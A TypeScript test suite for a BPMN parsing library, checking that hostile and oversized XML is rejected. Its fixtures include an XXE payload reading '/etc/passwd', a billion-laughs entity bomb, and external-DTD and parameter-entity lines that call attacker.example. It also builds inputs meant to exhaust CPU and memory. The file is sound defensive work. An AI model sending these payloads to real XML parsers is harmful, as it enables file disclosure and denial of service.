// Hostile, oversized and malformed input (CONCEPT §3, §6): rejected before
// or while parsing, always with a typed BpmnInputError; control and bidi
// characters never reach a fact.
import { readFile, readdir } from 'node:fs/promises';
import { createRequire } from 'node:module';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

import { BpmnModdle } from 'bpmn-moddle';
import type { ParseWarning } from 'bpmn-moddle';
import camunda from 'camunda-bpmn-moddle/resources/camunda.json' with { type: 'json' };
import zeebe from 'zeebe-bpmn-moddle/resources/zeebe.json' with { type: 'json' };
import { afterEach, describe, expect, it, vi } from 'vitest';

import type { FactKind } from '@analyzr/contracts';

import {
  BpmnInputError,
  DEFAULT_PARSE_LIMITS,
  MAX_KEY_LENGTH,
  MAX_LABEL_LENGTH,
  MAX_WARNINGS,
  applyAmendments,
  assertSafeXml,
  extractFacts,
  readAmendable,
} from '../src/index.ts';
import type { BpmnInputErrorCode, ExtractOptions, ExtractResult } from '../src/index.ts';
import {
  FOLLOWED_READER,
  MAX_NAMESPACES_IN_SCOPE,
  NAMESPACE_COPY_BUDGET,
  QUOTE_BUDGET,
  countMarkupWarnings,
} from '../src/markup-warnings.ts';
import type { MarkupLimits } from '../src/markup-warnings.ts';
import { ParseGuard, parseBpmn, readerNamespaces } from '../src/moddle.ts';
import type { ParseResult } from '../src/moddle.ts';
import { scanXml } from '../src/xml-scan.ts';

import {
  BPMN_NS,
  MODEL_KEY,
  definitions,
  extract,
  factOf,
  model,
  process,
} from './support/bpmn.ts';

const PROLOG = '<?xml version="1.0" encoding="UTF-8"?>';

/** extractFacts' limits of the markup pass. */
const LIMITS: MarkupLimits = {
  quoted: QUOTE_BUDGET,
  namespaces: MAX_NAMESPACES_IN_SCOPE,
  namespaceCopies: NAMESPACE_COPY_BUDGET,
};

async function rejection(
  xml: string | Uint8Array,
  opts: Partial<ExtractOptions> = {},
): Promise<BpmnInputError> {
  try {
    await extractFacts(xml, { modelKey: MODEL_KEY, ...opts });
  } catch (err) {
    expect(err).toBeInstanceOf(BpmnInputError);
    return err as BpmnInputError;
  }
  throw new Error('expected a BpmnInputError');
}

async function expectRejected(
  xml: string | Uint8Array,
  code: BpmnInputErrorCode,
  opts: Partial<ExtractOptions> = {},
): Promise<BpmnInputError> {
  const err = await rejection(xml, opts);
  expect(err.code, err.message).toBe(code);
  expect(err.name).toBe('BpmnInputError');
  return err;
}

/**
 * Markup with the warnings saxen 11.2.0 gives for it and the characters of
 * their start tags moddle-xml 12.3.1 quotes (up to the first space plus `>`,
 * else the whole tag).
 */
const MARKUP_CASES: Array<[xml: string, warnings: number, quoted: number]> = [
  [`<a b="1" c='2'/>`, 0, 0],
  [`<a b = "1"/>`, 6, 18],
  [`<a b="1"c="2"/>`, 1, 3],
  [`<a b/>`, 1, 3],
  [`<a b c="1"/>`, 1, 3],
  [`<a ä="1"/>`, 1, 3],
  [`<a b!!!="1"/>`, 3, 9],
  [`<a b="1" b="2" b="3"/>`, 2, 6],
  [`<a b="1'/>`, 1, 3],
  [`<a b="1/>`, 1, 3],
  [`<a xmlns:xmlns="u"/>`, 1, 3],
  [`<a x:b="1"/>`, 1, 3],
  [`<a xmlns:x="u" x:b="1"/>`, 0, 0],
  [`<r xmlns:x="u"><a x:b="1"/></r>`, 0, 0],
  [`<r><s xmlns:x="u"/><a x:b="1"/></r>`, 1, 3],
  [`<a bpmn:b="1" xsi:type="t" xml:lang="de" camunda:c="2"/>`, 0, 0],
  [`<a :b="1"/>`, 1, 3],
  [`x<a/>y`, 2, 0],
  [` <!-- c --> <a/> <?pi?> `, 0, 0],
  // without a space the whole tag, `/` and `>` included
  [`<a\tb="1"\tb="2"/>`, 1, 16],
  [`<a\tb="1"\tb="2"\tb="3">x</a>`, 2, 2 * 21],
  // up to the first space plus `>`
  [`<bpmn:task\tid="T"\ta!!="1" b="2" b="3"/>`, 3, 3 * 26],
  [`<a\nb="1"\nx:c="2"\ny:d="3"></a>`, 2, 2 * 25],
];

/**
 * Markup with the entries of its namespace matrix saxen copies as counted
 * (the camunda reader's matrix starts with 18) and as saxen 11.2.0 copies
 * them: a declaration in scope counts two entries, three for the default
 * namespace, and every declaration that changes the prefix's URI as
 * written.
 */
const NAMESPACE_CASES: Array<[xml: string, counted: number, copied: number]> = [
  [`<a/>`, 18, 18],
  [`<a xmlns:x="u"/>`, 20, 20],
  [`<r><a xmlns:x="u"/><b/></r>`, 18 + 20 + 18, 18 + 20 + 18],
  // the same URI as in scope changes nothing
  [`<r xmlns:x="u"><a xmlns:x="u"/><b/></r>`, 20, 20],
  [`<r xmlns:bpmn="${BPMN_NS}"><a/></r>`, 18, 18],
  // one copy per start tag after a change, at most
  [`<r><a xmlns:x="u"/><a xmlns:x="u"/><a xmlns:x="u"/></r>`, 18 + 3 * 20, 18 + 3 * 20],
  [`<r xmlns="urn:x"><a xmlns="urn:x"/><b xmlns="urn:y"/></r>`, 21 + 24, 21 + 22],
  [`<r xmlns:x="u"><a xmlns:x="v"/></r>`, 20 + 22, 20 + 20],
  [`<r xmlns:x="&#117;"><a xmlns:x="u"/></r>`, 20 + 22, 20],
];

/**
 * What bpmn-moddle as installed does with `xml`: the warnings saxen gives
 * for the markup, the characters of their start tags those about attributes
 * quote, and the entries of its namespace matrix saxen copies.
 */
async function readerCost(
  xml: string,
): Promise<{ warnings: number; quoted: number; namespaceCopies: number }> {
  const attribute =
    /^(illegal first char attribute name|missing attribute value|illegal attribute name char|illegal declaration of xmlns|attribute value quote missmatch|missing attribute value quotes|missing closing quotes|illegal character after attribute end|attribute <.*> already defined|missing namespace for prefix <.*>)$/s;
  const outside = /^non-whitespace outside of root node$/;
  const guard = new ParseGuard();
  // saxen's snapshot: Object.assign(Object.create(null), nsMatrix)
  let namespaceCopies = 0;
  const assign = Object.assign;
  const spy = vi
    .spyOn(Object, 'assign')
    .mockImplementation((target: object, ...sources: object[]) => {
      const source = sources.length === 1 ? sources[0] : undefined;
      if (
        source !== undefined &&
        Object.getPrototypeOf(target) === null &&
        Object.getPrototypeOf(source) === null &&
        Object.keys(target).length === 0
      ) {
        namespaceCopies += Object.keys(source).length;
      }
      return assign(target, ...sources) as object;
    });
  let warnings: ParseWarning[];
  try {
    warnings = (await parseBpmn(xml, 'camunda', guard)).warnings;
  } catch (err) {
    warnings = (err as { warnings?: ParseWarning[] }).warnings ?? [];
  } finally {
    spy.mockRestore();
  }
  const located = warnings.filter((w) => w.error instanceof Error);
  const reason = (w: ParseWarning) => (w.error as Error).message;
  const attributes = located.filter((w) => attribute.test(reason(w)));
  const texts = located.filter((w) => outside.test(reason(w)));
  // every warning of saxen's is one of these, the rest the element handlers'
  expect(attributes.length + texts.length + guard.elementWarnings, xml).toBe(located.length);
  const quoted = attributes.reduce(
    (sum, w) => sum + w.message.lastIndexOf(' detected\n\tline: ') - 'unparsable content '.length,
    0,
  );
  return { warnings: attributes.length + texts.length, quoted, namespaceCopies };
}

describe('DOCTYPE and ENTITY', () => {
  const xxe = `${PROLOG}
<!DOCTYPE definitions [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="D"><bpmn:process id="P" name="&xxe;" /></bpmn:definitions>`;

  const billionLaughs = `${PROLOG}
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  ${Array.from({ length: 9 }, (_, i) => `<!ENTITY lol${i + 1} "${`&lol${i === 0 ? '' : i};`.repeat(10)}">`).join('\n  ')}
]>
<bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="D"><bpmn:process id="P" name="&lol9;" /></bpmn:definitions>`;

  const cases: Array<[string, string, BpmnInputErrorCode]> = [
    ['XXE with an external file entity', xxe, 'doctype-forbidden'],
    ['billion laughs (entity expansion)', billionLaughs, 'doctype-forbidden'],
    [
      'external DTD',
      `${PROLOG}<!DOCTYPE definitions SYSTEM "http://attacker.example/evil.dtd"><bpmn:definitions xmlns:bpmn="${BPMN_NS}" />`,
      'doctype-forbidden',
    ],
    [
      'parameter entities',
      `<!DOCTYPE d [<!ENTITY % remote SYSTEM "http://attacker.example/x">%remote;]><bpmn:definitions xmlns:bpmn="${BPMN_NS}" />`,
      'doctype-forbidden',
    ],
    [
      'lower-case doctype',
      `<!doctype definitions><bpmn:definitions xmlns:bpmn="${BPMN_NS}" />`,
      'doctype-forbidden',
    ],
    [
      'DOCTYPE inside a comment (rejected conservatively)',
      `<!-- <!DOCTYPE x> --><bpmn:definitions xmlns:bpmn="${BPMN_NS}" />`,
      'doctype-forbidden',
    ],
    [
      'a stray ENTITY declaration',
      `<bpmn:definitions xmlns:bpmn="${BPMN_NS}"><!ENTITY x "y"></bpmn:definitions>`,
      'entity-forbidden',
    ],
  ];

  it.each(cases)('rejects %s', async (_name, xml, code) => {
    await expectRejected(xml, code);
    expect(() => assertSafeXml(xml)).toThrow(BpmnInputError);
  });

  it('rejects DOCTYPE in UTF-8 bytes with BOM', async () => {
    const bytes = Uint8Array.from([0xef, 0xbb, 0xbf, ...new TextEncoder().encode(xxe)]);
    await expectRejected(bytes, 'doctype-forbidden');
  });

  it('rejects billion laughs without expanding anything', async () => {
    const started = performance.now();
    await expectRejected(billionLaughs, 'doctype-forbidden');
    expect(performance.now() - started).toBeLessThan(1000);
  });
});

describe('size limit (5 MB per file)', () => {
  const max = DEFAULT_PARSE_LIMITS.maxBytes;

  it('is 5 MiB with 50,000 elements by default', () => {
    expect(DEFAULT_PARSE_LIMITS).toEqual({ maxBytes: 5 * 1024 * 1024, maxElements: 50_000 });
    expect(Object.isFrozen(DEFAULT_PARSE_LIMITS)).toBe(true);
  });

  it('accepts exactly the limit and rejects one byte more (string)', async () => {
    const atLimit = '<a/>'.padEnd(max, ' ');
    expect(assertSafeXml(atLimit)).toBe(atLimit);
    expect(() => assertSafeXml(`${atLimit} `)).toThrow(
      expect.objectContaining({ code: 'too-large' }),
    );
    await expectRejected(model('c7', '<bpmn:task id="T" />').padEnd(max + 1, ' '), 'too-large');
  });

  it('counts UTF-8 bytes, not characters', () => {
    const umlauts = 'ä'.repeat(max / 2 + 1); // fewer characters than the limit, more bytes
    expect(umlauts.length).toBeLessThan(max);
    expect(() => assertSafeXml(umlauts)).toThrow(expect.objectContaining({ code: 'too-large' }));
  });

  it('rejects oversized bytes before decoding them', async () => {
    await expectRejected(new Uint8Array(max + 1), 'too-large');
  });

  it('honours a lower limit', async () => {
    await expectRejected(model('c7', '<bpmn:task id="T" />'), 'too-large', {
      limits: { maxBytes: 100 },
    });
  });
});

describe('element limit (50,000 elements)', () => {
  it('rejects one element more than the default limit before parsing', async () => {
    const tasks = '<bpmn:task id="T" />'.repeat(DEFAULT_PARSE_LIMITS.maxElements);
    const xml = `<bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="D"><bpmn:process id="P">${tasks}</bpmn:process></bpmn:definitions>`;
    const err = await expectRejected(xml, 'too-many-elements');
    expect(err.message).toContain('50000');
  });

  it('counts start tags only: comments, CDATA and processing instructions do not count', async () => {
    const xml = `${PROLOG}<?pi <a><b>?><bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="D"><!-- <a><b><c><d> -->
      <bpmn:process id="P"><bpmn:task id="T"><bpmn:documentation><![CDATA[<x><y><z>]]></bpmn:documentation></bpmn:task></bpmn:process>
    </bpmn:definitions>`;
    // definitions, process, task, documentation
    const r = await extractFacts(xml, { modelKey: MODEL_KEY, limits: { maxElements: 4 } });
    expect(r.facts.find((f) => f.elementId === 'T')?.attrs.documentation).toBe('<x><y><z>');
    await expectRejected(xml, 'too-many-elements', { limits: { maxElements: 3 } });
  });

  it('rejects invalid limits as a programming error', async () => {
    await expect(
      extractFacts('<x/>', { modelKey: MODEL_KEY, limits: { maxElements: 0 } }),
    ).rejects.toThrow(TypeError);
    expect(() => assertSafeXml('<x/>', { maxBytes: Number.NaN })).toThrow(TypeError);
  });
});

describe('root tag scan', () => {
  it.each([
    [
      `<bpmn:definitions xmlns:bpmn="urn:b" id="D" targetNamespace='t'>`,
      'bpmn:definitions',
      [
        ['xmlns:bpmn', 'urn:b'],
        ['id', 'D'],
        ['targetNamespace', 't'],
      ],
    ],
    [
      `<d a = "1" a="2" b=\t'x &amp; &#x41;&#66;' >`,
      'd',
      [
        ['a', '1'],
        ['b', 'x & AB'],
      ],
    ],
    [
      `<d a b="c" d=e f="g"/>`,
      'd',
      [
        ['b', 'c'],
        ['f', 'g'],
      ],
    ],
    [`<d a/="b" c="d">`, 'd', [['c', 'd']]],
    [
      `<d\n\tx:y="1 > 2"\n\tz='"'/>`,
      'd',
      [
        ['x:y', '1 > 2'],
        ['z', '"'],
      ],
    ],
    [
      `<d a="1"b="2"c='3'>`,
      'd',
      [
        ['a', '1'],
        ['b', '2'],
        ['c', '3'],
      ],
    ],
    [`<d =="1" a=="2" b="3">`, 'd', [['b', '3']]],
  ])('reads %j as before', (xml, name, attributes) => {
    const { root } = scanXml(xml, 1);
    expect(root.name).toBe(name);
    expect([...root.attributes]).toEqual(attributes);
  });

  // A global, non-sticky scan for attributes retried every offset of a run
  // without `=`: 100,000 characters took 8 s, 5 MiB would take hours (CodeQL
  // js/polynomial-redos). Linear, 5 MiB takes 0.3 s; the bound leaves room
  // for a slow machine.
  it.each([
    ['a run of name characters', 'a'.repeat(DEFAULT_PARSE_LIMITS.maxBytes)],
    ['words without values', 'a b'.repeat(Math.floor(DEFAULT_PARSE_LIMITS.maxBytes / 3))],
  ])(
    'reads a 5 MiB root tag of %s in linear time',
    (_name, filler) => {
      const xml = `<bpmn:definitions xmlns:bpmn="${BPMN_NS}" ${filler} id="D"></bpmn:definitions>`;
      const started = performance.now();
      const { root } = scanXml(xml, DEFAULT_PARSE_LIMITS.maxElements);
      expect(performance.now() - started).toBeLessThan(5000);
      expect([...root.attributes]).toEqual([
        ['xmlns:bpmn', BPMN_NS],
        ['id', 'D'],
      ]);
    },
    30_000,
  );
});

describe('markup bpmn-moddle would warn on per character or attribute', () => {
  // saxen, the reader inside bpmn-moddle, warns once per illegal character of
  // an attribute name (and once per malformed attribute), and for every
  // warning moddle-xml rescans the document from its start to locate it: an
  // attribute name of 128k illegal characters took 1.8 s, 5 MiB would take
  // about 40 minutes. Every warning about an attribute also quotes its start
  // tag, so the quote budget below refuses most of them before parsing; the
  // rest are counted, and the server bounds what they cost by its CPU-time limit
  // (apps/server src/parse/).
  const MIB = 1024 * 1024;
  const call = (attributes: string) =>
    model('c7', `<bpmn:callActivity id="Call_1" calledElement="billing" ${attributes} />`);
  const many = (n: number, attribute: (i: number) => string) =>
    Array.from({ length: n }, (_, i) => attribute(i)).join(' ');

  it.each([
    [
      'illegal characters in an attribute name',
      call(`a${'!'.repeat(MIB)}="x"`),
      'illegal character in an attribute name',
    ],
    [
      'non-ASCII characters in an attribute name',
      call(`a${'ä'.repeat(MIB / 2)}="x"`),
      'illegal character in an attribute name',
    ],
    ['attributes without a value', call('a '.repeat(MIB / 2)), 'attribute without a value'],
    ['white space around =', call(many(50_000, (i) => `a${i} = "x"`)), 'attribute without a value'],
    ['duplicate attributes', call('a="x" '.repeat(MIB / 8)), 'attribute a defined twice'],
  ])(
    'refuses %s before parsing: their warnings would quote too much',
    async (_name, xml, reason) => {
      const started = performance.now();
      const err = await expectRejected(xml, 'not-xml');
      expect(performance.now() - started).toBeLessThan(1000);
      expect(err.message).toMatch(
        new RegExp(
          `^BPMN markup has malformed attributes \\(bpmn-moddle's warnings would quote more than 1048576 characters of their start tags\\); the first at offset \\d+: ${reason}$`,
        ),
      );
    },
  );

  it.each([
    [
      'attributes with an undeclared prefix',
      call(many(40_000, (i) => `x:a${i}="1"`)),
      'attribute x:a0 with an undeclared prefix',
      40_000,
    ],
    [
      'text outside the root element',
      `${model('c7', '')}${'x<!---->'.repeat(MIB / 8)}`,
      'text outside the root element',
      MIB / 8,
    ],
  ])('counts %s before parsing in linear time', (_name, xml, reason, warnings) => {
    const started = performance.now();
    const measured = countMarkupWarnings(xml, readerNamespaces('camunda'), LIMITS);
    expect(performance.now() - started).toBeLessThan(1000);
    expect(measured).toMatchObject({ count: warnings, exceeded: undefined });
    expect(measured.first?.reason).toBe(reason);
  });

  // Every warning about an attribute quotes its start tag, which moddle-xml
  // cuts only at its first space, and extractFacts sanitized every message
  // whole: 320 duplicate attributes in a 5 MiB tag without a space took
  // 2 to 4 minutes and 3.7 GiB. The warnings of a document may quote
  // QUOTE_BUDGET characters in all.
  const NS = `xmlns:bpmn="${BPMN_NS}"`;
  it.each<[string, () => string]>([
    [
      'a 5 MiB start tag separated by tabs',
      () =>
        `<bpmn:definitions ${NS} id="D"><bpmn:process\tid="P"\tv="${'\tA'.repeat(2_619_000)}"${'\ta="1"'.repeat(321)}></bpmn:process></bpmn:definitions>`,
    ],
    [
      'a 5 MiB start tag of control characters',
      () =>
        `<bpmn:definitions ${NS} id="D"><bpmn:process\tid="P"\tv="${'\t\x01'.repeat(2_619_000)}"${'\ta="1"'.repeat(321)}></bpmn:process></bpmn:definitions>`,
    ],
    [
      'a start tag whose first space follows a 5 MiB element name',
      () =>
        `<bpmn:definitions ${NS} id="D"><bpmn:process id="P"><bpmn:extensionElements><x:a${'A'.repeat(5_230_000)} xmlns:x="u"${' a="1"'.repeat(320)}/></bpmn:extensionElements></bpmn:process></bpmn:definitions>`,
    ],
  ])(
    'refuses duplicate attributes in %s before parsing',
    async (_name, body) => {
      const xml = body();
      expect(Buffer.byteLength(xml)).toBeLessThanOrEqual(DEFAULT_PARSE_LIMITS.maxBytes);
      const started = performance.now();
      const err = await expectRejected(xml, 'not-xml');
      // well under a second here; every message read took minutes
      expect(performance.now() - started).toBeLessThan(2000);
      expect(err.message).toMatch(
        /^BPMN markup has malformed attributes \(bpmn-moddle's warnings would quote more than 1048576 characters of their start tags\); the first at offset \d+: attribute a defined twice$/,
      );
    },
    30_000,
  );

  it('lets the warnings about attributes quote up to QUOTE_BUDGET characters', async () => {
    expect(QUOTE_BUDGET).toBe(2 ** 20);
    // a start tag of 16,384 characters without a space, quoted whole by each warning
    const task = (duplicates: number) => {
      const attributes = `\tid="T"${'\ta="1"'.repeat(duplicates + 1)}`;
      const filler = 'x'.repeat(16_382 - 'bpmn:task'.length - attributes.length - '\tv=""'.length);
      return `<bpmn:task${attributes}\tv="${filler}"></bpmn:task>`;
    };
    expect(task(64)).toHaveLength(16_384 + '</bpmn:task>'.length);
    const atBudget = model('c7', task(64));
    expect(countMarkupWarnings(atBudget, readerNamespaces('camunda'), LIMITS)).toMatchObject({
      count: 64,
      quoted: QUOTE_BUDGET,
      exceeded: undefined,
    });
    const started = performance.now();
    const result = await extract(atBudget);
    // a few hundred ms here: the first MAX_WARNINGS messages are read whole
    expect(performance.now() - started).toBeLessThan(5000);
    const quoting = result.warnings.filter((w) =>
      w.message.startsWith('unparsable content <bpmn:task id="T" a="1" a="1"'),
    );
    expect(quoting).toHaveLength(64);
    expect(result.facts.map((f) => f.elementId)).toContain('T');
    const err = await expectRejected(model('c7', task(65)), 'not-xml');
    expect(err.message).toContain('would quote more than 1048576 characters of their start tags');
  }, 30_000);

  // Each count is what saxen 11.2.0 emits for the same markup, each quote
  // what moddle-xml 12.3.1 writes into its messages (MARKUP_CASES; the
  // installed versions: 'the reader this follows' below).
  it.each(MARKUP_CASES)(
    'counts the warnings of %j as saxen gives them',
    (xml, warnings, quoted) => {
      expect(countMarkupWarnings(xml, readerNamespaces('camunda'), LIMITS)).toMatchObject({
        count: warnings,
        quoted,
      });
    },
  );

  it('refuses a namespace declaration xmlns: without a prefix before parsing', async () => {
    // saxen takes the alias '' for unset: `xmlns:="u"` after `xmlns:p="u"`
    // changed its namespace matrix on every element, which the count of
    // copies missed (49,000 such elements in 751 KB took 35 s). No export
    // writes it: it is not namespace-well-formed.
    const declaring = (n: number) =>
      `<bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="D" xmlns:="u"><bpmn:process id="P" xmlns:p="u"><bpmn:extensionElements>${'<c xmlns:="u"/>'.repeat(n)}</bpmn:extensionElements></bpmn:process></bpmn:definitions>`;
    const started = performance.now();
    const err = await expectRejected(declaring(49_000), 'not-xml');
    expect(performance.now() - started).toBeLessThan(1000);
    expect(err.message).toBe(
      'BPMN markup has a namespace declaration xmlns: without a prefix; at offset 0',
    );
    for (const xml of [
      `<bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="D"><bpmn:process id="P" xmlns:="${BPMN_NS}"/></bpmn:definitions>`,
      `<bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="D"><bpmn:process id="P"><bpmn:task id="T" xmlns:="" /></bpmn:process></bpmn:definitions>`,
    ]) {
      expect((await expectRejected(xml, 'not-xml')).message).toMatch(
        /^BPMN markup has a namespace declaration xmlns: without a prefix; at offset [1-9]\d*$/,
      );
    }
    // a malformed one is no declaration (saxen skips it with a warning)
    await extract(model('c7', '<bpmn:task id="T" xmlns:=u />'));
  });

  it('counts no such warning in any corpus model', async () => {
    const corpus = fileURLToPath(new URL('../../../eval/corpus/', import.meta.url));
    let models = 0;
    for (const landscape of ['_sample', 'nordwind-handel', 'stadtwerke-auental']) {
      const dir = path.join(corpus, landscape, 'models');
      for (const entry of await readdir(dir, { recursive: true })) {
        if (!entry.endsWith('.bpmn')) continue;
        const xml = await readFile(path.join(dir, entry), 'utf8');
        for (const extension of ['camunda', 'zeebe'] as const) {
          expect(
            countMarkupWarnings(xml, readerNamespaces(extension), LIMITS),
            entry,
          ).toMatchObject({
            count: 0,
            quoted: 0,
            first: undefined,
            exceeded: undefined,
          });
        }
        models++;
      }
    }
    expect(models).toBeGreaterThan(50);
  });
});

describe('namespace declarations (saxen copies all in scope after each change)', () => {
  // saxen hands moddle-xml a copy of its namespace matrix, every prefix in
  // scope, for the first start tag after a change: 225,000 declarations on
  // the root and 100 elements declaring one prefix each took 79 to 140 s,
  // without a warning. A document may have MAX_NAMESPACES_IN_SCOPE
  // declarations in scope at once and make saxen copy NAMESPACE_COPY_BUDGET
  // entries in all.
  const declarations = (n: number) =>
    Array.from({ length: n }, (_, i) => ` xmlns:p${i}="u${i}"`).join('');
  const doc = (root: string, body: string) =>
    `<bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="D"${root}><bpmn:process id="P">${body}</bpmn:process></bpmn:definitions>`;
  const declaring = (n: number) => '<bpmn:documentation xmlns:z="v"/>'.repeat(n);
  const cost = (xml: string) =>
    countMarkupWarnings(xml, readerNamespaces('camunda'), {
      ...LIMITS,
      namespaces: Number.POSITIVE_INFINITY,
      namespaceCopies: Number.POSITIVE_INFINITY,
    });

  it.each(NAMESPACE_CASES)('counts the entries saxen copies for %j', (xml, counted) => {
    expect(cost(xml).namespaceCopies).toBe(counted);
  });

  it('refuses more than MAX_NAMESPACES_IN_SCOPE declarations in scope before parsing', async () => {
    expect(MAX_NAMESPACES_IN_SCOPE).toBe(1000);
    const xml = doc(declarations(225_000), declaring(100));
    expect(Buffer.byteLength(xml)).toBeLessThanOrEqual(DEFAULT_PARSE_LIMITS.maxBytes);
    const started = performance.now();
    const err = await expectRejected(xml, 'not-xml');
    // about a second here (reading the root tag); every copy took 0.8 s
    expect(performance.now() - started).toBeLessThan(10_000);
    expect(err.message).toBe(
      'BPMN markup has more than 1000 namespace declarations in scope at once; at offset 0',
    );

    await extract(doc(declarations(999), declaring(1)));
    await expectRejected(doc(declarations(1001), ''), 'not-xml');
    // the one on the element is the 1,001st in scope
    const nested = await expectRejected(doc(declarations(1000), declaring(1)), 'not-xml');
    expect(nested.message).toMatch(/in scope at once; at offset [1-9]\d+$/);
    // the same prefix and URI as in scope again changes nothing
    expect(cost(doc(declarations(1000), '<bpmn:documentation xmlns:p0="u0"/>'))).toMatchObject({
      namespaces: 1000,
      exceeded: undefined,
    });
  }, 60_000);

  it('refuses declarations in more elements than NAMESPACE_COPY_BUDGET entries copied allow', async () => {
    expect(NAMESPACE_COPY_BUDGET).toBe(2 ** 21);
    // the root's copy of 218 entries, then one of 220 per element
    const xml = (n: number) => doc(declarations(100), declaring(n));
    expect(cost(xml(10)).namespaceCopies).toBe(218 + 10 * 220);
    const most = Math.floor((NAMESPACE_COPY_BUDGET - 218) / 220);
    expect(cost(xml(most))).toMatchObject({
      namespaceCopies: 218 + most * 220,
      exceeded: undefined,
    });
    const result = await extract(xml(most));
    expect(result.processes.map((p) => p.processId)).toEqual(['P']);
    const err = await expectRejected(xml(most + 1), 'not-xml');
    expect(err.message).toMatch(
      /^BPMN markup has namespace declarations in too many elements \(bpmn-moddle would copy more than 2097152 entries of the namespaces in scope\); at offset \d+$/,
    );
  }, 60_000);

  it('parses a document at both limits in about a second', async () => {
    // 1,000 in scope: a copy of 2,018 entries for each element declaring the last
    const n = Math.floor((NAMESPACE_COPY_BUDGET - 2016) / 2018);
    const xml = doc(declarations(999), declaring(n));
    expect(cost(xml)).toMatchObject({
      namespaces: 1000,
      namespaceCopies: 2016 + n * 2018,
      exceeded: undefined,
    });
    expect(NAMESPACE_COPY_BUDGET - cost(xml).namespaceCopies).toBeLessThan(2018);
    const started = performance.now();
    await extract(xml);
    // about a second here; without the limits a 5 MiB document took minutes
    expect(performance.now() - started).toBeLessThan(20_000);
    await expectRejected(doc(declarations(999), declaring(n + 1)), 'not-xml');
  }, 60_000);

  it('reads an export that declares namespaces anew on most elements, as Bizagi Modeler does', async () => {
    // Bizagi declares its prefix on every extension element and the default
    // namespace on every diagram element: about 19 entries copied per element
    const BIZAGI = 'http://www.bizagi.com/bpmn20';
    const DI = 'http://www.omg.org/spec/DD/20100524/DI';
    const DC = 'http://www.omg.org/spec/DD/20100524/DC';
    const shapes = 4500;
    const tasks = Array.from(
      { length: shapes },
      (_, i) =>
        `<task id="T${i}" name="Task ${i}"><extensionElements><bizagi:BizagiExtensions xmlns:bizagi="${BIZAGI}"><bizagi:BizagiProperties><bizagi:BizagiProperty name="bgColor" value="White" /></bizagi:BizagiProperties></bizagi:BizagiExtensions></extensionElements></task>`,
    ).join('\n');
    const diagram = Array.from(
      { length: shapes },
      (_, i) =>
        `<BPMNShape id="S${i}" bpmnElement="T${i}"><extension xmlns="${DI}" /><Bounds x="1" y="2" width="3" height="4" xmlns="${DC}" /><BPMNLabel id="L${i}"><extension xmlns="${DI}" /><Bounds x="1" y="2" width="3" height="4" xmlns="${DC}" /></BPMNLabel></BPMNShape>`,
    ).join('\n');
    const xml = `<?xml version="1.0"?>
<definitions xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" id="D" xmlns="${BPMN_NS}">
<process id="P" isExecutable="false">${tasks}</process>
<BPMNDiagram id="Dg" xmlns="http://www.omg.org/spec/BPMN/20100524/DI"><BPMNPlane id="Pl" bpmnElement="P">${diagram}</BPMNPlane></BPMNDiagram>
</definitions>`;
    const { root } = scanXml(xml, DEFAULT_PARSE_LIMITS.maxElements);
    expect(root.name).toBe('definitions');
    const elements = 4 + 11 * shapes;
    const measured = cost(xml);
    expect(measured.namespaceCopies / elements).toBeGreaterThan(15);
    // at the element limit still well within the budget
    expect((measured.namespaceCopies / elements) * DEFAULT_PARSE_LIMITS.maxElements).toBeLessThan(
      NAMESPACE_COPY_BUDGET / 2,
    );
    const result = await extract(xml);
    expect(result.facts.filter((f) => f.kind === 'task')).toHaveLength(shapes);
  }, 60_000);
});

describe('element warnings (recorded without a position)', () => {
  // moddle-xml gives every warning a line and a column, and saxen finds them
  // by matching every line break from the start of the document: 280 ms per
  // warning at the end of 5 MiB of line feeds. moddle-xml's element handlers
  // warn on every element the schema does not know where it stands, text in
  // an element that takes none and an illegal or duplicate id, and exports
  // have plenty: OMNITRACKER BPMN 13.1 puts an unknown element into the
  // documentation of every element, and an allowance of located warnings by
  // the document's size refused its exports from 473 KB on. The guard
  // records these warnings without the position, in constant time each.
  const MIB = 1024 * 1024;
  const plain = new BpmnModdle({ camunda });
  /** A reader warning without its position and quoted markup, which the guard leaves out. */
  const unlocated = (w: { message: string; error?: unknown }) => ({
    message: w.message.replace(
      /^unparsable content .*?detected\n\t(?:line: \d+\n\tcolumn: \d+\n\t)?nested error: /s,
      'unparsable content: ',
    ),
    error: w.error instanceof Error ? w.error.message : undefined,
  });

  const texts = () => 'x<!---->'.repeat(5 * (MIB / 8) - 512);

  // the bodies are built per test: five documents of 5 MiB at once slow the others down
  it.each<[string, () => string, number, string]>([
    [
      'unknown elements after 5 MiB of line feeds',
      () => `${'\n'.repeat(5 * MIB - 4096)}${'<bpmn:foo/>'.repeat(200)}`,
      200,
      'unparsable content <bpmn:foo> detected nested error: unknown type <bpmn:Foo>',
    ],
    [
      '49,990 unknown elements after 4.4 MiB of line feeds',
      () => `${'\n'.repeat(4.4 * MIB)}${'<bpmn:foo/>'.repeat(49_990)}`,
      49_990,
      'unparsable content <bpmn:foo> detected nested error: unknown type <bpmn:Foo>',
    ],
    [
      'duplicate ids after 5 MiB of line feeds',
      () => `${'\n'.repeat(5 * MIB - 8192)}${'<bpmn:task id="T" />'.repeat(200)}`,
      199,
      'unparsable content <bpmn:task> detected nested error: duplicate ID <T>',
    ],
    [
      'texts between comments in an element that takes none',
      texts,
      5 * (MIB / 8) - 512,
      // the line feed before it, written as a space
      'unparsable content detected nested error: unexpected body text < x>',
    ],
  ])(
    'reads %s as bpmn-moddle does, quickly',
    async (_name, body, warnings, first) => {
      const xml = model('c7', body());
      expect(Buffer.byteLength(xml)).toBeLessThanOrEqual(DEFAULT_PARSE_LIMITS.maxBytes);
      const started = performance.now();
      const result = await extract(xml);
      // a few hundred ms here; every warning located took minutes to hours
      expect(performance.now() - started).toBeLessThan(10_000);
      expect(result.processes.map((p) => p.processId)).toEqual(['Process_1']);
      expect(result.warnings).toHaveLength(MAX_WARNINGS + 1);
      expect(result.warnings[0]?.message).toBe(first);
